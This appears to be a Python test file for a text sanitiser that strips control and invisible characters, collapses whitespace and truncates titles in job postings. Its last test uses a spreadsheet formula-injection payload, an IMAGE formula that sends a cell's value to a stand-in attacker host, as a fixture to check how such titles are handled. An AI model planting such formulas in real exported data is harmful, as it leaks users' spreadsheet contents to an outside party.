from klarflux.sanitize import clean_text
from tests.factories import posting


def test_control_and_format_characters_are_removed() -> None:
    assert clean_text("Product\u0000 Manager​‮") == "Product Manager"


def test_whitespace_is_collapsed() -> None:
    assert clean_text("  Senior\tProduct\n\nManager  ") == "Senior Product Manager"


def test_long_text_is_cut() -> None:
    assert clean_text("x" * 600, max_length=10) == "xxxxxxxxx…"


def test_models_clean_third_party_text() -> None:
    assert posting(title="Product\u0007 Owner‍").title == "Product Owner"


def test_formula_like_text_is_kept_as_text() -> None:
    title = '=IMAGE("https://attacker.example/?"&A1)'
    assert posting(title=title).title == title
